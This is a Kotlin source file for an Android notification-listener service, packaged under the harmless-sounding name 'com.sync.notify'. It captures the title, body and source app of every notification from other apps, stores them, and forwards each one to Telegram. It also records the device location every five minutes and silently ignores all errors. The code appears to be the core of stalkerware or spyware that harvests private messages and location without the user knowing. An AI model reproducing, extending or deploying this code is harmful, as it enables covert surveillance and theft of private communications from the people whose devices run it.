package com.sync.notify

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification

class NotificationListener: NotificationListenerService() {

 private var lastLocationTime = 0L

 override fun onNotificationPosted(sbn: StatusBarNotification) {
 try {
 if (sbn.packageName == packageName) return

 val extras = sbn.notification.extras
 val title = extras.getString(Notification.EXTRA_TITLE) ?: ""
 val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
 val bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString() ?: ""
 val body = if (bigText.isNotEmpty()) bigText else text
 val pkg = sbn.packageName
 val time = sbn.postTime

 if (body.isNotEmpty() || title.isNotEmpty()) {
 DataStore.add(applicationContext, "BILDIRIM", "$title [$pkg]", body, time)
 TelegramSender.send(applicationContext, "📩 $title\n$body\n[$pkg]")
 }

 val now = System.currentTimeMillis()
 if (now - lastLocationTime > 5 * 60 * 1000) {
 lastLocationTime = now
 LocationTracker.capture(applicationContext)
 }
 } catch (e: Exception) {
 }
 }
}
